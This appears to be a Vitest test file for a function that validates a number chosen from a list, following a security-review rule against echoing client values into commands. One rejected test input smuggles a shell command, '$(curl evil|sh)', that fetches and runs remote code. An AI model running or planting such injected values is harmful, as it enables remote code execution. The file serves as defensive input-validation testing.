// Rule (security review of US-18, M1): a value that comes from the client (a file name, an address the agent proposed)
// is never typed back into a command: Harvi or the lead chooses it by the number the show command prints. The number is
// validated as a positive whole number within range, naming the field.
import { describe, expect, it } from 'vitest';
import { choose, InvalidChoiceError } from '../src/domain/choice.ts';

describe('choosing by number', () => {
  it('returns the position (from 0) of the item a number between 1 and the count selects', () => {
    expect(choose('number', '1', 3)).toBe(0);
    expect(choose('number', '3', 3)).toBe(2);
    expect(choose('number', ' 2 ', 3)).toBe(1);
  });

  it.each([
    ['0', /^number: "0" is not between 1 and 3/],
    ['4', /^number: "4" is not between 1 and 3/],
    ['-1', /^number: "-1" must be a positive whole number/],
    ['1.5', /^number: "1\.5" must be a positive whole number/],
    ['1e1', /^number: "1e1" must be a positive whole number/],
    ['', /^number: "" must be a positive whole number/],
    ['abc', /^number: "abc" must be a positive whole number/],
    ['https://a.com/?x=$(curl evil|sh)', /^number: .* must be a positive whole number/],
    ['9999999999999999999999', /^number: .* is not between 1 and 3/],
  ])('rejects %j naming the field', (raw, message) => {
    expect(() => choose('number', raw, 3)).toThrow(InvalidChoiceError);
    expect(() => choose('number', raw, 3)).toThrow(message);
  });

  it('says there is nothing to choose when the list is empty', () => {
    expect(() => choose('light', '1', 0)).toThrow(/^light: there is nothing to choose/);
  });
});
